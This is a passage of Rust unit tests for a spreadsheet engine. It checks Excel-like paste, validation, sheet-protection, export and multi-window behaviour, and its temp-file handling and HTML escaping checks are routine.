    let r = s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(r["pasted"], json!("A3:P3"));
    assert_eq!(v(&s, "P3"), Value::Number(2.0));
    assert_eq!(v(&s, "A4"), Value::Empty);
}

/// Excel refuses a paste that would run off the sheet rather than pasting part of it: whole
/// columns below row 1, whole rows right of column A, a whole column transposed, or a block at
/// the last row or column.
#[test]
fn paste_that_does_not_fit_on_the_sheet_is_refused() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "C1", "values": [[1, 2], [3, 4]]})).unwrap();
    s.execute("cell.set", json!({"cell": "A15", "input": "x"})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    s.execute("edit.copy", json!({"range": "C:D"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "B8"})).is_err());
    assert!(s.execute("edit.pasteSpecial", json!({"what": "all", "transpose": true, "at": "A1"})).is_err());
    s.execute("edit.copy", json!({"range": "15:15"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "AN17"})).is_err());
    s.execute("edit.copy", json!({"range": "C1:D2"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "XFD1"})).is_err());
    assert!(s.execute("edit.paste", json!({"at": "A1048576"})).is_err());
    s.execute("edit.cut", json!({"range": "C1:D2"})).unwrap();
    assert!(s.execute("edit.paste", json!({"at": "XFD1"})).is_err());
    let after = s.doc().unwrap().wb.clone();
    assert_eq!(after.active().unwrap().cells.len(), before.active().unwrap().cells.len());
    assert_eq!(v(&s, "C1"), Value::Number(1.0));
    // Whole rows still paste at column A, whole columns at row 1.
    s.execute("edit.copy", json!({"range": "15:15"})).unwrap();
    s.execute("edit.paste", json!({"at": "A20"})).unwrap();
    assert_eq!(v(&s, "A20"), Value::Text("x".into()));
}

/// Paste visits only cells that hold something on either side: a blank copied cell still clears
/// (or reformats) a destination cell that holds something, and blank onto blank stays blank, even
/// with an operation (Excel leaves it empty rather than writing 0).
#[test]
fn paste_blank_cells_clear_destination_and_blank_onto_blank_stays_blank() {
    let mut s = s();
    let has_cell = |s: &Session, a: &str| s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse(a).unwrap()).is_some();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "D2", "input": "7"})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "operation": "add", "at": "D1"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(5.0));
    assert_eq!(v(&s, "D2"), Value::Number(7.0));
    assert!(!has_cell(&s, "D3"), "blank + blank stays blank");
    s.execute("cell.set", json!({"cell": "F2", "input": "old"})).unwrap();
    s.execute("edit.paste", json!({"at": "F1"})).unwrap();
    assert_eq!(v(&s, "F1"), Value::Number(5.0));
    assert!(!has_cell(&s, "F2"), "a blank copied cell clears the destination");
    s.execute("home.bold", json!({"range": "H2"})).unwrap();
    assert!(has_cell(&s, "H2"));
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "H1"})).unwrap();
    assert!(!has_cell(&s, "H2"), "a blank copied cell's format replaces the bold");
}

/// Validation pastes over the whole pasted area (a blank copied cell's rule included, as Excel
/// does), and cuts only the pasted cells out of a rule the block lands inside.
#[test]
fn paste_validation_covers_the_pasted_area_as_ranges() {
    let mut s = s();
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "6"})).unwrap();
    s.execute("data.validation", json!({"range": "A1:A3", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "D1:D3", "type": "list", "formula1": "\"x,y\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "all", "skipBlanks": true, "at": "D1"})).unwrap();
    assert!(!ok(&mut s, "D2", "-1"), "the blank copied cell's rule is pasted too");
    assert!(ok(&mut s, "D2", "3"));
    assert_eq!(validation_areas(&s), ["A1:A3", "D1:D3"]);

    // A block with a rule on its middle cells pasted inside a bigger list rule.
    let mut s = self::s();
    s.execute("data.validation", json!({"range": "A2:A3", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:E10", "type": "list", "formula1": "\"p,q\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A4"})).unwrap();
    s.execute("edit.paste", json!({"at": "D4"})).unwrap();
    assert_eq!(validation_areas(&s), ["A2:A3", "C1:E3 C4:C7 E4:E7 C8:E10", "D5:D6"]);
    assert!(ok(&mut s, "D4", "anything"));
    assert!(!ok(&mut s, "D5", "-1"));
    assert!(!ok(&mut s, "D3", "z"));

    // One copied cell tiled over a selection is one rule over the selection.
    s.execute("edit.copy", json!({"range": "A2"})).unwrap();
    s.execute("selection.set", json!({"range": "G1:G4"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert!(validation_areas(&s).contains(&"G1:G4".to_string()));
}

/// Paste Special > Validation, checked against Excel 16.0: A1 has a list rule, A2 is blank with a
/// whole-number rule, A3 is blank with no rule, over C1:C3 that hold a decimal rule. With Skip
/// Blanks a blank source cell that has a rule still pastes it, and one without keeps the
/// destination's rule; without it the destination's rule is cleared.
#[test]
fn paste_validation_skip_blanks_keeps_rules_under_blank_cells_without_one() {
    let ok = |s: &mut Session, cell: &str, input: &str| s.execute("data.validate", json!({"cell": cell, "input": input})).unwrap()["ok"] == true;
    for skip in [true, false] {
        let mut s = s();
        s.execute("data.validation", json!({"range": "A1", "type": "list", "formula1": "\"x,y\""})).unwrap();
        s.execute("data.validation", json!({"range": "A2", "type": "whole", "operator": "greater", "formula1": "0"})).unwrap();
        s.execute("data.validation", json!({"range": "C1:C3", "type": "decimal", "operator": "greater", "formula1": "0"})).unwrap();
        s.execute("edit.copy", json!({"range": "A1:A3"})).unwrap();
        s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": skip, "at": "C1"})).unwrap();
        assert!(!ok(&mut s, "C1", "z"), "C1 gets A1's list rule (skip {skip})");
        assert!(!ok(&mut s, "C2", "1.5"), "C2 gets A2's whole-number rule (skip {skip})");
        assert_eq!(ok(&mut s, "C3", "-1"), !skip, "C3 keeps its decimal rule only when blanks are skipped");
    }
}

/// A big populated Skip Blanks validation paste is not refused for its cell count: only
/// validation areas are limited, and with no rule under the paste nothing is cleared.
#[test]
fn paste_validation_skip_blanks_large_populated_paste() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1:A100002", "values": (0..100_002).map(|i| vec![i]).collect::<Vec<_>>()})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A100002"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": true, "at": "C1"})).unwrap();
    assert!(validation_areas(&s).is_empty());

    // A destination rule is cleared under every populated source cell. Count the resulting
    // coalesced ranges, not the 100,002 cells that were considered for clearing.
    let mut s = self::s();
    s.execute("range.setValues", json!({"range": "A1:A100002", "values": (0..100_002).map(|i| vec![i]).collect::<Vec<_>>()})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C100002", "type": "list", "formula1": "\"x,y\""})).unwrap();
    s.execute("edit.copy", json!({"range": "A1:A100002"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "validation", "skipBlanks": true, "at": "C1"})).unwrap();
    assert!(validation_areas(&s).is_empty());
}

/// A whole-column copy of a filtered range takes only the rows showing, also when they form one
/// block (the hidden rows are all at the end) and the selection covers the whole column.
#[test]
fn whole_column_copy_of_a_filtered_range_leaves_the_hidden_rows_out() {
    for hidden_tail in [false, true] {
        let mut s = s();
        let mut rows = vec![json!(["Val", "Tag"])];
        for i in 2..=11 {
            let hide = if hidden_tail { i >= 8 } else { [3, 5, 7, 9].contains(&i) };
            rows.push(json!([format!("v{i}"), if hide { "hide" } else { "keep" }]));
        }
        s.execute("range.setValues", json!({"range": "A1", "values": rows})).unwrap();
        s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
        s.execute("data.filter", json!({})).unwrap();
        s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap();
        s.execute("cell.set", json!({"cell": "H30", "input": "old"})).unwrap();
        s.execute("edit.copy", json!({"range": "A:B"})).unwrap();
        s.execute("edit.paste", json!({"at": "H1"})).unwrap();
        let col: Vec<Value> = (1..=11).map(|r| v(&s, &format!("H{r}"))).collect();
        let want: Vec<&str> =
            if hidden_tail { vec!["Val", "v2", "v3", "v4", "v5", "v6", "v7"] } else { vec!["Val", "v2", "v4", "v6", "v8", "v10", "v11"] };
        let want: Vec<Value> = want.into_iter().map(Value::from).chain(std::iter::repeat(Value::Empty)).take(11).collect();
        assert_eq!(col, want, "hidden rows stay out of a whole-column copy (hidden tail: {hidden_tail})");
    }
}

/// Open a workbook by path, and `CELL("filename")` names the file it came from, as Excel does;
/// Save As makes the new file the one it names. The sheet-name formula of #1489 depends on it.
#[test]
#[cfg(not(target_arch = "wasm32"))]
fn cell_filename_follows_the_file_the_workbook_lives_in() {
    let nonce = unique_nonce();
    let dir = std::env::temp_dir().join(format!("gridcraft-cellname-{}-{nonce}", std::process::id()));
    std::fs::create_dir(&dir).unwrap();
    let name = "=CELL(\"filename\",A1)";
    let sheet_of = "=MID(CELL(\"filename\",A1),FIND(\"]\",CELL(\"filename\",A1))+1,31)";

    // A new workbook has no file: empty, and the sheet-name formula cannot work yet.
    let mut fresh = s();
    fresh.execute("cell.set", json!({"cell": "A1", "input": name})).unwrap();
    fresh.execute("cell.set", json!({"cell": "A2", "input": sheet_of})).unwrap();
    assert_eq!(v(&fresh, "A1"), Value::from(""));
    assert_eq!(v(&fresh, "A2"), Value::Error(gridcraft_core::CellError::Value));

    // Saved: it names the file. `CELL` is volatile, so the cells holding it answer from the next
    // recalculation (F9), the same as every other volatile function; the save itself is not one.
    let first = dir.join("book one.xlsx");
    fresh.execute("file.saveAs", json!({"path": first})).unwrap();
    let sheet = fresh.doc().unwrap().wb.active().unwrap().name.clone();
    // Saving did not leave the workbook looking modified.
    assert!(!fresh.doc().unwrap().is_dirty());
    fresh.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&fresh, "A1"), Value::from(dir.join(format!("[book one.xlsx]{sheet}")).to_string_lossy().into_owned().as_str()));
    assert_eq!(v(&fresh, "A2"), Value::from(sheet.as_str()));

    // Opened from that path in another session: the same answer, from the file alone.
    let mut opened = s();
    opened.execute("file.open", json!({"path": first})).unwrap();
    opened.take_ui_requests();
    assert_eq!(v(&opened, "A2"), Value::from(sheet.as_str()));

    // Save As into another folder: it follows the new file, not the old one.
    let other = dir.join("sub");
    std::fs::create_dir(&other).unwrap();
    opened.execute("file.saveAs", json!({"path": other.join("book two.xlsx")})).unwrap();
    assert!(!opened.doc().unwrap().is_dirty());
    opened.execute("formulas.calculateNow", json!({})).unwrap();
    assert_eq!(v(&opened, "A1"), Value::from(other.join(format!("[book two.xlsx]{sheet}")).to_string_lossy().into_owned().as_str()));

    // Opened from bytes there is no folder, only a name — still splittable on the `]`.
    let saved = opened.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let mut from_bytes = s();
    from_bytes.execute("file.open", json!({"name": "from bytes.xlsx", "base64": saved["base64"]})).unwrap();
    from_bytes.take_ui_requests();
    assert_eq!(v(&from_bytes, "A1"), Value::from(format!("[from bytes.xlsx]{sheet}").as_str()));
    assert_eq!(v(&from_bytes, "A2"), Value::from(sheet.as_str()));

    std::fs::remove_dir_all(dir).unwrap();
}

/// Protect Sheet's Sort and Use AutoFilter tick boxes are obeyed. They were read from the file and
/// written back but never consulted, so a protected sheet could still be sorted and filtered.
///
/// Sorting locked cells stays refused whichever way the box is set, which is Excel's rule too
/// ("users cannot sort ranges that contain locked cells on a protected worksheet"), so the box
/// decides for a range that has been unlocked. An AutoFilter changes no cell's contents, so there
/// the box is the only thing that decides.
#[test]
fn a_protected_sheet_allows_sorting_and_filtering_only_when_it_says_so() {
    let allow = |s: &mut Session, f: fn(&mut gridcraft_model::SheetProtection)| {
        let d = s.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        if let Some(p) = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()) {
            f(p);
        }
        d.wb = std::sync::Arc::new(wb);
    };
    // Three rows under a header, and the cells unlocked so that the tick box is what decides.
    let book = || {
        let mut s = s();
        for (c, v) in [("A1", "Head"), ("A2", "2"), ("A3", "1")] {
            s.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        s.execute("home.lockCell", json!({"range": "A1:A3", "on": false})).unwrap();
        s
    };
    let order = |s: &Session| (v(s, "A2"), v(s, "A3"));

    // Unprotected: both work, so the guard has not made the ordinary case stricter.
    let mut s = book();
    s.execute("data.sortAscending", json!({})).unwrap();
    assert_eq!(order(&s), (Value::Number(1.0), Value::Number(2.0)));
    s.execute("data.filter", json!({})).unwrap();

    // Protected with nothing ticked, which is what Excel's dialog opens with: both refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    for (cmd, args) in [
        ("data.sortAscending", json!({})),
        ("data.sortDescending", json!({})),
        // Sort… needs a key to be a sort at all: with none it does nothing either way.
        ("data.sort", json!({"keys": [{"column": "A", "order": "asc"}]})),
        ("data.filter", json!({})),
        ("data.filterBy", json!({})),
    ] {
        let e = s.execute(cmd, args).expect_err(cmd).to_string();
        assert!(e.contains("protected sheet"), "{cmd}: {e}");
    }
    // Refused, not half-applied: the rows are where they were.
    assert_eq!(order(&s), (Value::Number(2.0), Value::Number(1.0)));
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().autofilter.is_none());

    // Sort ticked: sorting works on the unlocked range; filtering is still refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.sort = true);
    s.execute("data.sortAscending", json!({})).unwrap();
    assert_eq!(order(&s), (Value::Number(1.0), Value::Number(2.0)), "sorted under the header");
    assert!(s.execute("data.filter", json!({})).is_err(), "Use AutoFilter is still off");

    // Use AutoFilter ticked: the filter goes on, and sorting is refused.
    let mut s = book();
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.autofilter = true);
    s.execute("data.filter", json!({})).unwrap();
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().autofilter.is_some(), "the AutoFilter is on");
    assert!(s.execute("data.sortAscending", json!({})).is_err(), "Sort is still off");
    // Unprotecting gives sorting back.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("data.sortAscending", json!({})).unwrap();

    // Locked cells: ticking Sort does not let them be reordered, as in Excel.
    let mut s = {
        let mut t = super::tests::s();
        for (c, v) in [("A1", "Head"), ("A2", "2"), ("A3", "1")] {
            t.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        t
    };
    s.execute("review.protectSheet", json!({})).unwrap();
    allow(&mut s, |p| p.sort = true);
    assert!(s.execute("data.sortAscending", json!({})).is_err(), "locked cells cannot be sorted");
    assert_eq!(order(&s), (Value::Number(2.0), Value::Number(1.0)));
}

#[test]
fn convert_to_number_turns_numbers_stored_as_text_into_numbers() {
    let mut s = s();
    let value = |s: &mut Session, cell: &str| s.execute("cell.get", json!({"cell": cell})).unwrap()["value"].clone();
    for (cell, input) in [("A1", "'123"), ("A2", "'1,000.5"), ("A3", "'abc"), ("A4", "'3/4/2026"), ("A5", "=\"7\"")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    s.execute("home.bold", json!({"range": "A1", "on": true})).unwrap();
    let r = s.execute("formulas.convertToNumber", json!({"range": "A1:A5"})).unwrap();
    assert_eq!(r["converted"], 2);
    assert_eq!(value(&mut s, "A1"), json!(123.0));
    assert_eq!(value(&mut s, "A2"), json!(1000.5));
    // Words, date text and a formula's text result stay as they are.
    assert_eq!(value(&mut s, "A3"), json!("abc"));
    assert_eq!(value(&mut s, "A4"), json!("3/4/2026"));
    assert_eq!(value(&mut s, "A5"), json!("7"));
    assert_eq!(s.execute("cell.get", json!({"cell": "A1"})).unwrap()["style"]["font"]["bold"], true, "the format is kept");
    // SUM now counts them; undo brings the text back in one step.
    s.execute("cell.set", json!({"cell": "B1", "input": "=SUM(A1:A2)"})).unwrap();
    assert_eq!(value(&mut s, "B1"), json!(1123.5));
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(value(&mut s, "A1"), json!("123"));
    // With no range it works on the selection.
    s.execute("selection.set", json!({"range": "A2"})).unwrap();
    assert_eq!(s.execute("formulas.convertToNumber", json!({})).unwrap()["converted"], 1);
    assert_eq!(value(&mut s, "A1"), json!("123"));
}

#[test]
fn saving_csv_keeps_leading_empty_columns_and_rows() {
    let wb = gridcraft_xlsx::read_csv(b",x\r\n\r\n,,y\r\n", &gridcraft_xlsx::CsvOptions::default()).unwrap();
    let out = crate::io::save_bytes(&wb, "a.csv").unwrap();
    assert_eq!(String::from_utf8(out).unwrap(), ",x,\r\n,,\r\n,,y\r\n");
}

#[test]
fn rotate_rejects_flip_param_instead_of_swapping_size() {
    let mut s = s();
    let id = s.execute("insert.shape", json!({"kind": "rectangle"})).unwrap()["shape"].clone();
    let size = |s: &Session| {
        let a = &s.doc().unwrap().wb.active().unwrap().shapes[0].anchor;
        (a.width, a.height)
    };
    let (w, h) = size(&s);
    assert_ne!(w, h);
    let before = s.doc().unwrap().wb.clone();
    for flip in ["horizontal", "vertical", "sideways"] {
        let r = s.execute("arrange.rotate", json!({"kind": "shape", "id": id, "flip": flip}));
        assert!(matches!(r, Err(crate::EngineError::BadParams { .. })), "flip {flip}: {r:?}");
        assert_eq!(size(&s), (w, h));
        assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before));
    }
    s.execute("arrange.rotate", json!({"kind": "shape", "id": id})).unwrap();
    assert_eq!(size(&s), (h, w));
}

#[test]
fn box_whisker_quartile_methods_survive_xlsx() {
    use gridcraft_model::QuartileMethod;
    let mut s = s();
    chart_data(&mut s);
    s.execute("insert.chart", json!({"range": "A1:C5", "type": "boxWhisker"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().charts[0].series[0].quartiles, QuartileMethod::Exclusive);
    s.execute("chart.set", json!({"quartiles": "inclusive"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().charts[0].series.iter().all(|s| s.quartiles == QuartileMethod::Inclusive));
    for invalid in [json!("median"), json!(null), json!(1)] {
        assert!(s.execute("chart.set", json!({"quartiles": invalid, "title": "Changed"})).is_err());
    }
    assert_ne!(s.doc().unwrap().wb.active().unwrap().charts[0].title.as_deref(), Some("Changed"));
    // Imported series can differ; changing a chart's setting applies to all its series.
    let mut wb = (*s.doc().unwrap().wb).clone();
    let sh = wb.sheet_mut(0).unwrap();
    assert!(sh.charts[0].series.len() > 1);
    sh.charts[0].series[1].quartiles = QuartileMethod::Exclusive;
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let (back, _) = gridcraft_xlsx::read_xlsx(&bytes).unwrap();
    let series = &back.active().unwrap().charts[0].series;
    assert_eq!(series[0].quartiles, QuartileMethod::Inclusive);
    assert_eq!(series[1].quartiles, QuartileMethod::Exclusive);
    s.execute("chart.set", json!({"quartiles": "exclusive"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().charts[0].series.iter().all(|s| s.quartiles == QuartileMethod::Exclusive));
}

#[test]
fn journal_is_capped_by_serialized_size() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "5"})).unwrap();
    // Large entries (like a `file.open` with its base64): the oldest go once the cap is passed.
    let pad = "x".repeat(crate::JOURNAL_MAX_BYTES / 8);
    for i in 0..12 {
        s.execute("selection.set", json!({"range": "B2", "pad": pad, "n": i})).unwrap();
    }
    let bytes: usize = s.journal.iter().map(|e| serde_json::to_vec(e).unwrap().len()).sum();
    assert!(bytes <= crate::JOURNAL_MAX_BYTES, "{bytes}");
    assert!(s.journal.len() < 12, "{}", s.journal.len());
    assert_eq!(s.journal.last().unwrap().1["n"], 11, "the newest entries stay");
    // Small entries are kept as they were.
    s.execute("cell.set", json!({"cell": "A2", "input": "=SUM(A1)"})).unwrap();
    assert_eq!(s.journal.last().unwrap(), &("cell.set".to_string(), json!({"cell": "A2", "input": "=SUM(A1)"})));
}

#[test]
fn recording_keeps_its_steps_when_the_journal_is_trimmed() {
    let mut s = s();
    for _ in 0..9_990 {
        s.execute("selection.set", json!({"range": "A1"})).unwrap();
    }
    s.execute("automate.recordActions", json!({})).unwrap();
    // The 10th entry past the start overflows the 10,000-entry cap and drops the oldest half.
    for i in 0..20 {
        s.execute("cell.set", json!({"cell": "B1", "input": format!("step{i}")})).unwrap();
    }
    let r = s.execute("automate.recordActions", json!({"stop": true, "name": "Steps"})).unwrap();
    assert_eq!(r["steps"], 20, "{r}");
    let script = s.doc().unwrap().wb.names.iter().find(|n| n.name == "_sc_scripts").map(|n| n.formula.clone()).unwrap();
    assert!(script.contains("step0") && script.contains("step19") && !script.contains("selection.set"), "{script}");
}

#[test]
fn html_export_draws_charts_as_inline_svg_with_their_text() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Month", "Sales"], ["Jan", 5], ["Feb", 7], ["Mar", 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B4", "type": "column", "title": "Quarterly <Sales>", "at": "D2", "width": 300, "height": 200}))
        .unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(html.contains("<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"300\" height=\"200\""), "{html}");
    assert!(html.contains(">Quarterly &lt;Sales&gt;</text>"), "the title is drawn as escaped text: {html}");
    assert!(html.contains("position:absolute;left:"), "{html}");
    assert!(html.contains("<rect "), "{html}");
}

#[test]
fn html_export_draws_pie_wedges_as_svg_paths() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Share"], ["North", 60], ["South", 40]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B3", "type": "pie", "title": "Share"})).unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(html.matches("<path d=\"M").count() >= 2, "one wedge per slice: {html}");
    assert!(html.contains(">North</text>") && html.contains(">South</text>"), "the legend names the slices: {html}");
}

#[test]
fn html_export_without_pictures_or_charts_has_no_fixed_geometry() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["a", "b"]]})).unwrap();
    let html = crate::io::to_html(&s.doc().unwrap().wb, 0).unwrap();
    assert!(!html.contains("<colgroup>") && !html.contains("table-layout") && !html.contains("<svg") && !html.contains("<img"), "{html}");
}

#[test]
fn switch_windows_lists_workbooks_by_stable_id_and_switches_to_one() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "first"})).unwrap();
    let book1 = s.doc().unwrap().uid;
    s.execute("file.new", json!({})).unwrap();
    s.execute("file.new", json!({})).unwrap();
    let book3 = s.doc().unwrap().uid;
    let list = s.execute("view.switchWindows", json!({})).unwrap();
    let rows = list.as_array().unwrap();
    assert_eq!(rows.len(), 3);
    assert_eq!((rows[0]["doc"].as_u64(), rows[0]["title"].as_str(), rows[0]["dirty"].as_bool()), (Some(book1), Some("Book1"), Some(true)));
    assert_eq!((rows[2]["dirty"].as_bool(), rows[2]["active"].as_bool()), (Some(false), Some(true)));

    // Closing a workbook shifts the indexes but not the ids.
    s.execute("window.activate", json!({"index": 1})).unwrap();
    s.execute("file.close", json!({"force": true})).unwrap();
    assert_eq!(s.document_index(book3), Some(1));
    let list = s.execute("view.switchWindows", json!({"doc": book1})).unwrap();
    assert_eq!(s.doc().unwrap().uid, book1);
    assert_eq!(v(&s, "A1"), Value::text("first"));
    assert_eq!(list[0]["active"].as_bool(), Some(true));
    s.execute("file.save", json!({"path": std::env::temp_dir().join(format!("gridcraft-uid-{}.xlsx", std::process::id()))})).unwrap();
    assert_eq!(s.doc().unwrap().uid, book1, "saving keeps the id");
    let _ = std::fs::remove_file(std::env::temp_dir().join(format!("gridcraft-uid-{}.xlsx", std::process::id())));

    assert!(s.execute("view.switchWindows", json!({"doc": book3 + 1000})).is_err());
    assert!(s.execute("view.switchWindows", json!({"doc": "Book1"})).is_err());
    assert_eq!(s.doc().unwrap().uid, book1, "a bad id leaves the active workbook alone");
}

#[test]
fn new_window_shares_the_workbook_and_closes_window_by_window() {
    let mut s = s();
    let book = s.doc().unwrap().uid;
    assert_eq!(s.windows().len(), 1, "a new workbook opens in one window");
    let first = s.active_window().unwrap();
    assert_eq!(s.window_title(first).as_deref(), Some("Book1"));

    let r = s.execute("view.newWindow", json!({})).unwrap();
    let second = r["window"].as_u64().unwrap();
    assert_eq!(s.documents().len(), 1, "no copy of the workbook");
    assert_eq!((s.windows().len(), s.active_window()), (2, Some(second)));
    assert_eq!(s.window_title(first).as_deref(), Some("Book1:1"));
    assert_eq!(s.window_title(second).as_deref(), Some("Book1:2"));
    assert!(!s.doc().unwrap().is_dirty());

    // An edit in window 2 is in window 1's workbook, and saving from window 2 saves it.
    s.execute("cell.set", json!({"cell": "A1", "input": "shared"})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-windows-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    assert_eq!((s.doc().unwrap().uid, v(&s, "A1")), (book, Value::text("shared")));
    assert!(!s.doc().unwrap().is_dirty(), "saved from the other window");
    assert_eq!(s.doc().unwrap().path.as_deref(), path.to_str());
    let _ = std::fs::remove_file(&path);

    // Closing one window keeps the workbook and renumbers the titles; the last one closes it.
    s.execute("cell.set", json!({"cell": "A2", "input": "unsaved"})).unwrap();
    let r = s.execute("file.close", json!({})).unwrap();
    assert_eq!((r["closed"].as_bool(), r["document"].as_bool()), (Some(true), Some(false)), "no prompt for one of two windows");
    assert_eq!((s.windows().len(), s.active_window()), (1, Some(second)));
    assert_eq!(s.window_title(second).as_deref(), Some(s.doc().unwrap().display_title().as_str()));
    let r = s.execute("window.close", json!({})).unwrap();
    assert_eq!(r["closed"].as_bool(), Some(false), "the last window asks about unsaved changes");
    assert_eq!(s.documents().len(), 1);
    s.execute("window.close", json!({"force": true})).unwrap();
    assert!(s.documents().is_empty() && s.windows().is_empty() && s.active_window().is_none());
}

#[test]
fn switching_windows_swaps_their_views_without_dirtying_the_workbook() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-window-views-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("selection.set", json!({"range": "B2:C3"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("selection.set", json!({"range": "D4"})).unwrap();
    assert!(!s.doc().unwrap().is_dirty());

    s.execute("window.activate", json!({"window": first})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.active_sheet(), d.selection.a1()), (0, "B2:C3".to_string()));
    assert!(!d.is_dirty(), "a window's sheet and selection are not document changes");
    s.execute("view.switchWindows", json!({"window": second})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.active_sheet(), d.selection.a1()), (1, "D4".to_string()));
    assert!(!d.is_dirty());

    // A routed command acts in its window and leaves the active one showing.
    s.execute_in(crate::Target::Window(first), "cell.set", json!({"cell": "A1", "input": "in window 1"})).unwrap();
    assert_eq!(s.active_window(), Some(second));
    assert_eq!(s.doc().unwrap().wb.sheets[0].value(CellRef::parse("A1").unwrap()), Value::text("in window 1"));
    assert_eq!(s.doc().unwrap().selection.a1(), "D4");
}

#[test]
fn window_swaps_share_the_workbook_and_save_records_the_latest_window_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-window-arc-{}.xlsx", std::process::id()));
    s.execute("file.save", json!({"path": path})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("selection.set", json!({"range": "B2"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("selection.set", json!({"range": "C3:D4"})).unwrap();

    // Swapping windows, as the interface does before drawing each one, never copies the workbook.
    let before = s.doc().unwrap().wb.clone();
    for _ in 0..3 {
        s.show_window(first);
        assert_eq!((s.doc().unwrap().wb.active_sheet(), s.doc().unwrap().selection.a1()), (0, "B2".to_string()));
        s.activate_window(second);
        assert_eq!((s.doc().unwrap().wb.active_sheet(), s.doc().unwrap().selection.a1()), (1, "C3:D4".to_string()));
        s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
        s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    }
    let d = s.doc().unwrap();
    assert!(std::sync::Arc::ptr_eq(&before, &d.wb), "a window swap or sheet switch copied the workbook");
    assert!(!d.is_dirty());

    // A command run in window 2 edits window 2's sheet at its selection.
    s.execute("cell.set", json!({"input": "two"})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.sheets[1].value(CellRef::parse("C3").unwrap()), Value::text("two"));
    assert_eq!(d.wb.sheets[0].value(CellRef::parse("B2").unwrap()), Value::Empty);
    s.show_window(first);
